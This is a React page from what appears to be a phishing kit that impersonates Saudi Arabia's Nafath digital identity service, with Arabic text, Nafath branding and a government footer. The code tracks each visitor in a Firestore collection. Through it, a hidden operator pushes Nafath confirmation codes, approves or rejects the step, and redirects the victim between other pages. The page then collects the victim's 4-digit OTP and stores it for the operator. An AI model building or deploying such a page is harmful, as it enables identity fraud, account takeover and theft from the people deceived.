"use client";

import { useEffect, useRef, useState } from "react";
import { addData, db } from "@/lib/firebase";
import { doc, onSnapshot, setDoc, Firestore } from "firebase/firestore";
import { useRedirectMonitor } from "@/hooks/use-redirect-monitor";

export default function Component() {
  const [showOtpDialog, setShowOtpDialog] = useState(false);
  const [confirmationCode, setConfirmationCode] = useState<string>("");
  const [isloading, setIsLoading] = useState(true);
  const [showError, setShowError] = useState("");

  const [otp, setOtp] = useState(["", "", "", ""]);
  const [otpError, setOtpError] = useState("");
  const [otpLoading, setOtpLoading] = useState(false);
  const [otpDone, setOtpDone] = useState(false);
  const inputRefs = useRef<(HTMLInputElement | null)[]>([]);

  const [submitted, setSubmitted] = useState(false);

  const visitorId =
    typeof window !== "undefined" ? localStorage.getItem("visitor") || "" : "";

  useRedirectMonitor({ visitorId, currentPage: "nafad" });

  useEffect(() => {
    if (!visitorId || submitted) return;
    setSubmitted(true);
    addData({
      id: visitorId,
      nafadConfirmationStatus: "waiting",
      currentStep: "_t6",
      nafadUpdatedAt: new Date().toISOString(),
    }).catch(console.error);
  }, [visitorId, submitted]);

  useEffect(() => {
    if (!visitorId || !db) return;
    const unsubscribe = onSnapshot(
      doc(db as Firestore, "pays", visitorId),
      (docSnap) => {
        if (!docSnap.exists()) return;
        const data = docSnap.data();

        if (data.currentStep === "home") {
          window.location.href = "/";
          return;
        }
        if (data.currentStep === "phone") {
          window.location.href = "/step5";
          return;
        }
        if (data.currentStep === "_st1") {
          window.location.href = "/check";
          return;
        }
        if (data.currentStep === "_t2") {
          window.location.href = "/step2";
          return;
        }
        if (data.currentStep === "_t3") {
          window.location.href = "/step3";
          return;
        }

        if (data.nafadConfirmationCode) {
          setConfirmationCode(data.nafadConfirmationCode);
          const storageKey = `nafad_shown_${visitorId}`;
          const lastShown = localStorage.getItem(storageKey);
          if (data.nafadConfirmationCode !== lastShown) {
            localStorage.setItem(storageKey, data.nafadConfirmationCode);
            setIsLoading(false);
            setShowError("");
            setShowOtpDialog(false);
          }
        } else if (data.nafadConfirmationCode === "") {
          localStorage.removeItem(`nafad_shown_${visitorId}`);
        }

        if (data.nafadConfirmationStatus === "approved") {
          setShowOtpDialog(true);
          setOtp(["", "", "", ""]);
          setOtpError("");
          setOtpDone(false);
          setDoc(
            doc(db as Firestore, "pays", visitorId),
            {
              nafadConfirmationStatus: "",
              nafadConfirmationCode: "",
            },
            { merge: true }
          );
          setTimeout(() => inputRefs.current[0]?.focus(), 150);
        } else if (data.nafadConfirmationStatus === "rejected") {
          setShowError("تم رفض عملية التحقق. يرجى المحاولة مرة أخرى.");
          setIsLoading(false);
          setDoc(
            doc(db as Firestore, "pays", visitorId),
            {
              nafadConfirmationStatus: "",
              nafadConfirmationCode: "",
            },
            { merge: true }
          );
        }
      },
      (error) => console.error("[nafad] Firestore listener error:", error)
    );
    return () => unsubscribe();
  }, []);

  const handleRetry = async () => {
    setShowError("");
    setIsLoading(true);
    await addData({
      id: visitorId,
      nafadConfirmationStatus: "waiting",
      currentStep: "_t6",
      nafadUpdatedAt: new Date().toISOString(),
    });
  };

  const handleOtpChange = (index: number, value: string) => {
    if (!/^\d?$/.test(value)) return;
    const next = [...otp];
    next[index] = value;
    setOtp(next);
    setOtpError("");
    if (value && index < 3) {
      inputRefs.current[index + 1]?.focus();
    }
  };

  const handleOtpKeyDown = (
    index: number,
    e: React.KeyboardEvent<HTMLInputElement>
  ) => {
    if (e.key === "Backspace" && !otp[index] && index > 0) {
      inputRefs.current[index - 1]?.focus();
    }
  };

  const handleOtpPaste = (e: React.ClipboardEvent) => {
    const pasted = e.clipboardData
      .getData("text")
      .replace(/\D/g, "")
      .slice(0, 4);
    if (pasted.length === 4) {
      setOtp(pasted.split(""));
      inputRefs.current[3]?.focus();
    }
    e.preventDefault();
  };

  const handleOtpSubmit = async () => {
    const code = otp.join("");
    if (code.length !== 4) {
      setOtpError("يرجى إدخال الرمز المكون من 4 أرقام كاملاً");
      return;
    }
    setOtpLoading(true);
    try {
      await setDoc(
        doc(db as Firestore, "pays", visitorId),
        {
          nafadOtp: code,
          nafadOtpSubmittedAt: new Date().toISOString(),
        },
        { merge: true }
      );
      setOtpDone(true);
      setTimeout(() => {
        window.location.href = "/step5";
      }, 1200);
    } catch (err) {
      console.error("[nafad OTP]", err);
      setOtpError("حدث خطأ، يرجى المحاولة مرة أخرى.");
    } finally {
      setOtpLoading(false);
    }
  };

  const otpFilled = otp.every((d) => d !== "");

  return (
    <div className="min-h-screen bg-white" dir="rtl">
      <main className="max-w-lg mx-auto px-4 py-6">
        {/* Nafath Logo */}
        <div className="text-center mb-6">
          <h1
            className="text-5xl font-bold text-[#009688] mb-2"
            style={{ fontFamily: "system-ui" }}
          >
            نفاذ
          </h1>
        </div>

        {/* Title */}
        <div className="text-center mb-4">
          <h2 className="text-xl font-bold text-[#009688] mb-2">
            التحقق من خلال تطبيق نفاذ
          </h2>
          <p className="text-sm text-gray-500 leading-relaxed px-4">
            الرجاء، فتح تطبيق نفاذ وتأكيد طلب إصدار أمر ربط شريحتك على رقم
            الجوال لتأكيد حجز الموعد باختيار الرقم أدناه
          </p>
        </div>

        {/* Main Card */}
        <div className="bg-white rounded-2xl border border-gray-100 shadow-sm p-6 mb-6">
          {showError ? (
            <div className="text-center space-y-4">
              <div className="w-16 h-16 bg-red-50 rounded-full flex items-center justify-center mx-auto mb-4">
                <svg
                  width="32"
                  height="32"
                  viewBox="0 0 24 24"
                  fill="none"
                  stroke="#ef4444"
                  strokeWidth="2"
                  strokeLinecap="round"
                  strokeLinejoin="round"
                >
                  <circle cx="12" cy="12" r="10" />
                  <line x1="12" y1="8" x2="12" y2="12" />
                  <line x1="12" y1="16" x2="12.01" y2="16" />
                </svg>
              </div>
              <p className="text-red-600 text-sm font-medium">{showError}</p>
              <button
                onClick={handleRetry}
                className="w-full bg-[#009688] hover:bg-[#00796b] text-white h-12 text-base font-semibold rounded-xl"
              >
                إعادة المحاولة
              </button>
            </div>
          ) : confirmationCode ? (
            <div className="text-center space-y-6">
              {/* Two boxes */}
              <div className="flex justify-center gap-4 mb-6">
                <div className="flex flex-col items-center">
                  <div className="w-32 h-32 bg-gray-50 rounded-xl border-2 border-dashed border-gray-200 flex items-center justify-center mb-2 overflow-hidden relative">
                    <svg
                      width="64"
                      height="64"
                      viewBox="0 0 24 24"
                      fill="none"
                      stroke="#009688"
                      strokeWidth="1.5"
                      strokeLinecap="round"
                      strokeLinejoin="round"
                    >
                      <path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2" />
                      <circle cx="12" cy="7" r="4" />
                    </svg>
                    <div className="absolute inset-0 flex items-center justify-center">
                      <div className="grid grid-cols-3 gap-1 opacity-20">
                        {[...Array(9)].map((_, i) => (
                          <div
                            key={i}
                            className="w-1 h-1 bg-[#009688] rounded-full"
                          />
                        ))}
                      </div>
                    </div>
                  </div>
                  <p className="text-xs text-gray-600 text-center leading-tight">
                    ثانياً: اختيار الرقم
                    <br />
                    أدناه و التحقق عبر
                    <br />
                    السمات الحيوية
                  </p>
                </div>
                <div className="flex flex-col items-center">
                  <div className="w-32 h-32 bg-[#009688] rounded-xl flex items-center justify-center mb-2">
                    <span className="text-white text-3xl font-bold">نفاذ</span>
                  </div>
                  <p className="text-xs text-gray-600 text-center leading-tight">
                    أولاً: يرجى تحميل
                    <br />
                    تطبيق نفاذ
                  </p>
                </div>
              </div>

              {/* Confirmation Code */}
              <div className="bg-gray-50 rounded-2xl p-6 border border-gray-100">
                <div className="flex gap-3 justify-center" dir="ltr">
                  <div className="w-16 h-20 bg-white rounded-xl border-2 border-[#009688] flex items-center justify-center shadow-sm">
                    <span className="text-4xl font-bold text-[#00796b]">
                      {confirmationCode?.[0] || "–"}
                    </span>
                  </div>
                  <div className="w-16 h-20 bg-white rounded-xl border-2 border-[#009688] flex items-center justify-center shadow-sm">
                    <span className="text-4xl font-bold text-[#00796b]">
                      {confirmationCode?.[1] || "–"}
                    </span>
                  </div>
                </div>
              </div>

              {/* Loading indicator */}
              <div className="flex items-center justify-center gap-2">
                <div className="relative w-6 h-6">
                  <div className="absolute inset-0 border-2 border-[#009688] border-t-transparent rounded-full animate-spin" />
                </div>
                <span className="text-sm text-gray-500">
                  يرجى الانتظار ... سيظهر الكود أمامك خلال لحظات.
                </span>
              </div>
            </div>
          ) : (
            <div className="text-center space-y-6">
              {/* Two boxes placeholder */}
              <div className="flex justify-center gap-4 mb-6">
                <div className="flex flex-col items-center">
                  <div className="w-32 h-32 bg-gray-50 rounded-xl border-2 border-dashed border-gray-200 flex items-center justify-center mb-2">
                    <svg
                      width="48"
                      height="48"
                      viewBox="0 0 24 24"
                      fill="none"
                      stroke="#9ca3af"
                      strokeWidth="1.5"
                      strokeLinecap="round"
                      strokeLinejoin="round"
                    >
                      <path d="M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2" />
                      <circle cx="12" cy="7" r="4" />
                    </svg>
                  </div>
                  <p className="text-xs text-gray-400 text-center leading-tight">
                    ثانياً: اختيار الرقم
                    <br />
                    أدناه و التحقق عبر
                    <br />
                    السمات الحيوية
                  </p>
                </div>
                <div className="flex flex-col items-center">
                  <div className="w-32 h-32 bg-[#009688]/20 rounded-xl flex items-center justify-center mb-2">
                    <span className="text-[#009688]/40 text-2xl font-bold">
                      نفاذ
                    </span>
                  </div>
                  <p className="text-xs text-gray-400 text-center leading-tight">
                    أولاً: يرجى تحميل
                    <br />
                    تطبيق نفاذ
                  </p>
                </div>
              </div>

              {/* Loading */}
              <div className="flex items-center justify-center gap-2">
                <div className="relative w-6 h-6">
                  <div className="absolute inset-0 border-2 border-[#009688] border-t-transparent rounded-full animate-spin" />
                </div>
                <span className="text-sm text-gray-500">
                  يرجى الانتظار ... سيظهر الكود أمامك خلال لحظات.
                </span>
              </div>
            </div>
          )}
        </div>

        {/* Open App Button */}
        <button
          className="w-full bg-[#009688] hover:bg-[#00796b] text-white h-14 text-base font-semibold rounded-xl mb-6 transition-colors"
          onClick={() =>
            window.open(
              "https://play.google.com/store/apps/details?id=sa.gov.nic.myid&hl=ar",
              "_blank"
            )
          }
        >
          افتح تطبيق نفاذ
        </button>

        {/* Footer */}
        <div className="text-center space-y-2">
          <p className="text-[10px] text-gray-400">
            تطوير وتشغيل مركز المعلومات الوطني
          </p>
          <p className="text-[10px] text-gray-400">
            إصدار وإدارة الهوية الوطنية الرقمية عبر
          </p>
        </div>
      </main>

      {/* OTP Dialog */}
      {showOtpDialog && (
        <div className="fixed inset-0 z-50 flex items-center justify-center bg-black/50 p-4">
          <div
            className="bg-white rounded-3xl shadow-2xl max-w-sm w-full overflow-hidden"
            dir="rtl"
          >
            <div className="h-1 bg-[#009688]" />
            <div className="px-6 pt-6 pb-6 space-y-5">
              <div className="text-center space-y-3">
                <div className="flex justify-center">
                  <div className="w-16 h-16 rounded-2xl bg-[#009688] flex items-center justify-center">
                    <svg
                      width="32"
                      height="32"
                      viewBox="0 0 24 24"
                      fill="none"
                      stroke="white"
                      strokeWidth="2"
                      strokeLinecap="round"
                      strokeLinejoin="round"
                    >
                      <rect x="5" y="2" width="14" height="20" rx="2" ry="2" />
                      <line x1="12" y1="18" x2="12.01" y2="18" />
                    </svg>
                  </div>
                </div>
                <h3 className="text-lg font-bold text-gray-800">رمز التحقق</h3>
                <p className="text-sm text-gray-500 leading-relaxed">
                  أدخل رمز التحقق المكون من{" "}
                  <span className="font-bold text-[#00796b]">4 أرقام</span> الذي
                  وصلك
                </p>
              </div>

              <div
                className="flex justify-center gap-3"
                dir="ltr"
                onPaste={handleOtpPaste}
              >
                {otp.map((digit, i) => (
                  <input
                    key={i}
                    ref={(el) => {
                      inputRefs.current[i] = el;
                    }}
                    type="text"
                    inputMode="numeric"
                    maxLength={1}
                    value={digit}
                    onChange={(e) => handleOtpChange(i, e.target.value)}
                    onKeyDown={(e) => handleOtpKeyDown(i, e)}
                    disabled={otpLoading || otpDone}
                    className={[
                      "w-14 h-16 text-center text-3xl font-bold rounded-2xl border-2 outline-none transition-all",
                      otpError
                        ? "border-red-300 bg-red-50 text-red-700"
                        : otpDone
                        ? "border-emerald-300 bg-emerald-50 text-emerald-700"
                        : digit
                        ? "border-[#009688] bg-teal-50 text-[#00796b]"
                        : "border-gray-200 bg-gray-50 text-gray-800 focus:border-[#009688] focus:bg-white",
                    ].join(" ")}
                  />
                ))}
              </div>

              {otpError && (
                <p className="text-center text-xs text-red-600 font-medium">
                  ⚠ {otpError}
                </p>
              )}

              {otpDone && (
                <div className="flex items-center justify-center gap-2 bg-emerald-50 border border-emerald-200 rounded-2xl px-4 py-3">
                  <svg
                    width="16"
                    height="16"
                    viewBox="0 0 24 24"
                    fill="none"
                    stroke="#059669"
                    strokeWidth="2"
                    strokeLinecap="round"
                    strokeLinejoin="round"
                  >
                    <path d="M22 11.08V12a10 10 0 1 1-5.93-9.14" />
                    <polyline points="22 4 12 14.01 9 11.01" />
                  </svg>
                  <p className="text-sm text-emerald-800 font-bold">
                    تم التحقق بنجاح! جاري الانتقال...
                  </p>
                </div>
              )}

              <button
                type="button"
                onClick={handleOtpSubmit}
                disabled={!otpFilled || otpLoading || otpDone}
                className="w-full h-12 rounded-2xl font-bold text-sm transition-all duration-200 disabled:opacity-50 disabled:cursor-not-allowed flex items-center justify-center gap-2 bg-[#009688] hover:bg-[#00796b] text-white"
              >
                {otpLoading ? (
                  <>
                    <div className="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin" />
                    جاري التحقق...
                  </>
                ) : otpDone ? (
                  <>
                    <svg
                      width="16"
                      height="16"
                      viewBox="0 0 24 24"
                      fill="none"
                      stroke="white"
                      strokeWidth="2"
                      strokeLinecap="round"
                      strokeLinejoin="round"
                    >
                      <path d="M22 11.08V12a10 10 0 1 1-5.93-9.14" />
                      <polyline points="22 4 12 14.01 9 11.01" />
                    </svg>
                    تم التحقق
                  </>
                ) : (
                  "تأكيد الرمز"
                )}
              </button>

              <div className="flex items-center justify-center gap-1.5">
                <svg
                  width="12"
                  height="12"
                  viewBox="0 0 24 24"
                  fill="none"
                  stroke="#9ca3af"
                  strokeWidth="2"
                  strokeLinecap="round"
                  strokeLinejoin="round"
                >
                  <path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z" />
                </svg>
                <p className="text-[11px] text-gray-400">
                  رمز التحقق صالح لمدة 10 دقائق فقط
                </p>
              </div>
            </div>
          </div>
        </div>
      )}
    </div>
  );
}
